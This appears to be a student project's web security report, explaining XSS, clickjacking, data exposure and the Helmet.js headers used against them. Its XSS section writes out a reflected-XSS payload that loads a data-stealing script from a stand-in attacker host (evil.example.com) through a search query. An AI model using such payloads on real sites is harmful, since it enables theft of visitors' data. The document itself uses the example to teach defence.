---

## Table of contents
 
1. [Sensitive Data Exposure](#Sensitive-Data-Exposure)
2. [DNS Prefetch Control](#DNS-Prefetch-Control)
3. [Content Security Policy](#Content-Security-Policy)
4. [Referrer Policy](#Referrer-Policy)
5. [Hide Powered By](#Hide-Powered-By)
6. [Cross Site Scripting](#Cross-Site-Scripting)
7. [Strict Transport Security](#Strict-Transport-Security) 
8. [X Frame Options](#X-Frame-Options)
9. [Insufficient Logging And Monitoring](#Insufficient-Logging-And-Monitoring)

---


## Security Report Summary by [securityheaders.com](https://securityheaders.com "security report")


<h1 align="center">
  <a>
    <img src="./img/security headers.jpg" width="780" height="260" alt="security report">
  </a>
</h1>

## Sensitive Data Exposure

As the name suggests, this security threat occurs when the web application doesn’t adequately protect sensitive information like session tokens, passwords, banking information, location, health data, or any other similar crucial data whose leak can be critical for the user.

### Sensitive Data Exposure Vulnerability 

- Hardcoding data like tokens, secret keys, passwords and database's credentials in the source code.

- Logging sensitive data in server logs.

- Data stored in plain text, such as passwords or credit card data

- Lack of HTTPS on authenticated pages

- Using old or weak cryptographic algorithms.

- Hashed passwords with lack of salt, making the password easily cracked

### Sensitive Data Exposure Vulnerability Attack Scenarios

- ****Use of HTTP instead of HTTPS****

**Scenario #1**: A site doesn’t use or enforce TLS for all pages or supports weak encryption. An attacker monitors network traffic (e.g. at an insecure wireless network), downgrades connections from HTTPS to HTTP, intercepts requests, and steals the user’s session cookie. The attacker then replays this cookie and hijacks the user’s (authenticated) session, accessing or modifying the user’s private data.

- **Use of unsalted or simple hashes to store sensitive data**

**Scenario #1**: Passwords can be exposed when hashed passwords are stored without salt, meaning it was not fully protected via cryptography, making the password easily unencrypted. Hashed and salted passwords refer to the storage of the password on the server, in which the password (salted or not) is converted into a type of word puzzle that the server knows how to read. If a website’s hashing isn’t strong, then passwords can easily be read during a data exposure.

### How To Defend Against Sensitive Data Exposure

First, we needed to determine what data our site collects that could be considered sensitive. After a thorough study on that matter we decided information like email addresses, users's id, tokens, passwords, users's English level and finally phone numbers (if provided by the user) should all be considered sensitive information.

One way to defend against attackers gaining access to sensitive data is through thorough review of the application code and environment. When we reviewed the application, we focused particularly on the proper usage of secure cryptographic algorithms, safe storage of secret keys, transport security and identify any occurrences of missing cryptographic protection. 

Here is some of the precautions we took : 

1. **We store passwords using strong adaptive and salted hashing functions**. 

To achieve that we used a npm library **`Bcrypt`**. Bcrypt allows us to choose the value of saltRounds, which gives us control over the cost of processing the data. The higher this number is, the longer it takes for the machine to calculate the hash associated with the password. It is important when choosing this value, to select a number high enough that someone who tries to find the password for a user by brute force, requires so much time to generate all the possible hash of passwords that does not compensate him. And on the other hand, it needed be small enough so as not to end the user’s patience when registering and logging in (this patience is not usually very high). By default, the saltRounds value is 10 but we went with 20.

2. **Website only available via HTTPS**

If a website accepts a connection through HTTP and redirects to HTTPS, visitors may initially communicate with the non-encrypted version of the site before being redirected, if, for example, the visitor types `http://kotsapp.herokuapp.com/home` or even just `kotsapp.herokuapp.com`. This creates an opportunity for a man-in-the-middle attack. The redirect could be exploited to direct visitors to a malicious site instead of the secure version of the site.

We added the HTTP `Strict-Transport-Security` header that informs the browser that it should never load a site using HTTP and should automatically convert all attempts to access the site using HTTP to HTTPS requests instead. Once a browser sees this header, it will only visit the site over HTTPS for the next 60 days:

```js 
// Sets "Strict-Transport-Security: max-age=5184000".
app.use(helmet.hsts({
  maxAge: sixtyDaysInSeconds,
  includeSubDomains: true
}))
```

> For the moment the site is deployed on Heroku so out of the box the site is already in HTTPS but we added this header in case developers want a deploying option other than Heroku.

## DNS Prefetch Control

- **The attack**

When you visit a URL, your browser has to look up the domain’s IP address. For example, it has to resolve https://kotsapp.herokuapp.com to 93.184.216.34. This process is called DNS.

Browsers can start these DNS requests before the user even clicks a link or loads a resource from somewhere. This improves performance when the user clicks the link, but has privacy implications for users. It can appear as if a user is visiting things they aren’t visiting.

- **The header**

The `X-DNS-Prefetch-Control` header tells browsers whether they should do DNS prefetching. To disable DNS prefetching, we set the `X-DNS-Prefetch-Control` header to off. 

```js
// Sets "X-DNS-Prefetch-Control: off".
app.use(helmet.dnsPrefetchControl());
```

## Content Security Policy

**Content Security Policy (CSP)** is one of the main web-based security mechanisms which helps server administrators to reduce their risks caused by Cross-Site-Scripting (XSS) or code injection attacks. The CSP is nothing more than a policy that defines from where and to where a something can be loaded and fetched. A CSP compatible browser will then only execute scripts loaded in source files received from those `allowlisted` domains, ignoring all other script.

### CSP Attacks

The nastiest attack is probably cross-site scripting (XSS), which is when a hacker puts malicious JavaScript onto your page. If I can run JavaScript on your page, I can do a lot of bad things, from stealing authentication cookies to logging every user action.

There are other things attackers can do, even if they can’t execute JavaScript. For example, if he could put a tiny, transparent 1x1 image on your site, He could get a pretty good idea of how much traffic your site gets. If he could get a vulnerable browser plugin like Flash to run, He could exploit its flaws and do things you don’t want!

### What did we put in place to prevent such attacks ? 

One of the tricky things about these injection attacks is that the browser doesn’t know what’s good and what’s bad. How can it tell the difference between a legitimate JavaScript file and a malicious one? In many cases, it can’t… unless you’ve defined a Content Security Policy.

Configuring `Content-Security-Policy` involves adding the `Content-Security-Policy` HTTP header to a web page and giving it values to control resources the user agent is allowed to load for that page. For example, a page that uploads and displays images could allow images from anywhere, but restrict a form action to a specific endpoint. A properly designed Content Security Policy helps protect a page against a cross site scripting attack.

Our policy was to allow only resources needed by our application such as styles from `https://fonts.googleapis.com`. We set a header that looks like this:

```js
app.use(helmet.contentSecurityPolicy({
    directives: {
        defaultSrc: ["'self'"],
        styleSrc: ["'self'", 'https://fonts.googleapis.com']
   }
}));
```

This effectively tells the browser “only load things that are from my own domain”. If you’re running `https://kotsapp.herokuapp.com` and a user tries to load `https://kotsapp.herokuapp.com/static/index.js`, it’ll work just fine. But if a user tries to load `http://evil.com/evil.js`, it won’t load at all!

The `defaultSrc` policy directive is a fallback for other resource types when they don't have policies of their own such as `scriptSrc` & `imgSrc`. The `defaultSrc` directive will prevent inline scripts from running, as well as block the use of `eval()`. Now we’ve whitelisted `self` and `https://fonts.googleapis.com`. Our app will be able to load CSS from there, but nothing else. The app won’t even be able to load JavaScript or images from that URL, only stylesheets. 


## Referrer Policy

The **Referrer-Policy** HTTP header controls how much referrer information (sent via the Referer header) should be included with requests.

### What's a referrer?

When a user clicks a link on one site, the origin, that takes them to another site, the destination site receives information about the origin the user came from. This is how people get metrics like those provided by Google Analytics on where their traffic came from. For example, if you click a link on `https://kotsapp.herokuapp.com/index.html` that takes you to `https://www.ephec.be`, Ephec’s servers will see `Referer: https://kotsapp.herokuapp.com`. This can have privacy implications.

### The referrer problem

**Scenario #1**: If you are visiting a site that knows your identity (i.e. any site you're logged into), then this site may receive referrer URLs of other pages on the web that you have visited. For example, you may visit a web page about a particular medical condition, click a link on that page to a site that knows your identity, and now that site can associate your identity with having visited that particular medical webpage.

### How did we fix this?

We added the Referrer-Policy header on our server to control what information is sent through the Referer header. This referer header lets us know where the inbound visitor came from, and is really handy, but there are cases where we may want to control or restrict the amount of information present in this header like the path or even whether the header is sent at all. 

The Referrer Policy is issued via a HTTP response header with the same name, Referrer-Policy, and can contain many directives such as `same-origin`, `no-referrer-when-downgrade`, `strict-origin-when-cross-origin`,`strict-origin`.  

We went with the **strict-origin-when-cross-origin**. It will not allow any information to be sent when a scheme downgrade happens (the user is navigating from HTTPS to HTTP). 

```js
// Sets "Referrer-Policy: strict-origin-when-cross-origin".
app.use(helmet.referrerPolicy({ policy: 'strict-origin-when-cross-origin'}))
```

Here is an example : 

<table>
<thead>
<tr><th>Source</th><th>Destination</th><th>Referrer</th></tr></thead>
<tbody>
<tr><td>https://kotsapp.herokuapp.com/blog1</td><td>https://kotsapp.herokuapp.com/blog2</td><td>https://kotsapp.herokuapp.com/blog1</td></tr>
<tr><td>https://kotsapp.herokuapp.com/blog1</td><td>https://facebook.com</td><td>https://kotsapp.herokuapp.com</td></tr>
<tr><td>https://kotsapp.herokuapp.com/blog1</td><td>http://kotsapp.herokuapp.com/blog2</td><td>NULL</td></tr>
<tr><td>https://kotsapp.herokuapp.com/blog1</td><td>http://facebook.com</td><td>NULL</td></tr>
</tbody>
</table>

## Hide Powered By

The **X-Powered-By** header gives information on the technology that's supporting the Web Server. With typical values like ASP.NET or PHP/5.4.0, this is another piece of information that we can remove from public display.

### The attack

Hackers can exploit known vulnerabilities in Express and Node if they know you’re using it. Express (and other web technologies like PHP) set an X-Powered-By header with every request, indicating what technology powers the server. Express, for example, sets this, which is a dead giveaway that your server is powered by Express.

A hacker can use this information to their advantage. If they know of a vulnerability in Express or Node and they see your site is Express-powered, they can be more targeted.

### How did we fix this ? 

The fix is to simply remove the header.

To be fair, if a determined hacker doesn’t see this header, they won’t suddenly give up. They could look for other clues to find out that you’re using Node, or they could simply try a bunch of attacks and see if any of them work. It's important to note omitting this header doesn’t mean that nobody can exploit vulnerabilities; it may slow him down slightly or discourage a lazy hacker.

There is also a slight performance benefit when removing this header because fewer bytes need to be sent.

```js
app.disable('x-powered-by')
```


## Cross Site Scripting

Cross-site Scripting (XSS) is a client-side code injection attack. The attacker aims to execute malicious scripts in a web browser of the victim by including malicious code in a legitimate web page or web application.

### XSS vulnerabilities

An XSS vulnerability arises when web applications take data from users and dynamically include it in web pages without first properly validating the data. XSS vulnerabilities allow an attacker to execute arbitrary commands and display arbitrary content in a victim user's browser. A successful XSS attack leads to an attacker controlling the victim’s browser or account on the vulnerable web application. 

**Scenario #1**: For example, let’s say you run a search engine called Goober. Every time you do a search, it displays your search terms right above your results. For example, let’s say we’ve searched for “javascript jokes”. When you do a search, your search terms also appear in your query string. The full URL might look something like this:

`https://goober.example.com/search?query=javascript+jokes`

The search results might look like the screenshot below. Notice how the text appears right on the page:

<h1 align="center">
    <a><img width="533" height="310" src="./img/xss-filter-ok.png" alt="xss" /></a>
</h1>

What if we could search for something like `<script src="http://evil.example.com/steal-data.js"></script>`? That URL would look like this:

`https://goober.example.com/search?query=<script%20src="http://evil.example.com/steal-data.js"></script>`

And here’s how it would appear on your page:

<h1 align="center">
    <a><img width="533" height="310" src="./img/xss-filter-malicious.png" alt="xss" /></a>
</h1>

Suddenly, a malicious JavaScript file was executed just because you visited a URL! That’s not good.

### XSS attack prevention

It’s relatively easy for browsers to detect simple XSS. In the example above, browsers could choose not to execute the JavaScript inside a `<script>` tag if it matches what’s in the query string. Some browsers do this detection by default, but some don’t. So we added the HTTP **X-XSS-Protection** response header which is a feature of Internet Explorer, Chrome and Safari that stops pages from loading when they detect reflected cross-site scripting (XSS) attacks.

```js 
// Sets "X-XSS-Protection: 1; mode=block".
app.use(helmet.xssFilter())
```

Although these protections are largely unnecessary in modern browsers (like those mentioned above) when sites implement a strong **Content-Security-Policy** that disables the use of inline JavaScript ('unsafe-inline') that we already covered in this security report. But we added this header to provide protections for users of older web browsers that don't yet support CSP.

> `mode=block` means the browser will prevent rendering of the page if an attack is detected.

## Strict Transport Security

- **The attack**

HTTPS is a secure protocol. HTTP, by contrast, is not. HTTP users are vulnerable to person-in-the-middle attacks and nothing sent is encrypted. I like to think of insecure HTTP as “anything goes”.

- **The header**

The Strict-Transport-Security HTTP header tells browsers to stick with HTTPS and never visit the insecure HTTP version. Once a browser sees this header, it will only visit the site over HTTPS for the next 60 days:

```js
const sixtyDaysInSeconds = 5184000
app.use(helmet.hsts({
  maxAge: sixtyDaysInSeconds,
  includeSubDomains: true
}))
```

## X Frame Options

- **The attack**

The attacker wants you to click something that you don’t actually want to click, and they do it by hiding the link/button behind something else that they can trick you into clicking on. Clickjacking can be used to get you to click anything you don’t want to. These things include unintentional endorsements on social networks, clicking advertisements etc...


- **The header**

The `X-Frame-Options` header tells browsers to prevent a webpage from being put in an **iframe**. When browsers load iframes, they’ll check the value of the X-Frame-Options header and abort loading if it’s not allowed.

The header has three options but the one we chose is `X-Frame-Options: SAMEORIGIN`

```js
app.use(helmet.frameguard({ action: 'sameorigin' }))
```
This will prevent anyone from putting the page in an iframe unless it’s on the same origin. That generally means that we can put our own pages in iframes, but nobody else can.

## Insufficient Logging And Monitoring

This helps the us detect easily where and when something went wrong which saves a lot time. We set up as well an **_uptimerobot_** to monitor our website and send us a message just in case the website went down. 

<h1 align="center">
    <a><img width="1025" height="962" src="./img/monitor.PNG" alt="monitor" /></a>
</h1>

## References

- https://developer.mozilla.org/en-US/
- https://owasp.org/www-project-top-ten/
- https://www.cloudflare.com/learning/security/what-is-web-application-security/
- https://github.com/helmetjs/helmet
- https://scotthelme.co.uk/ 
- https://www.guru99.com/web-security-vulnerabilities.html
- https://www.ptsecurity.com/ww-en/analytics/web-vulnerabilities-2020/
- https://securityboulevard.com/2020/11/top-10-web-application-vulnerabilities-and-how-to-mitigate-them/

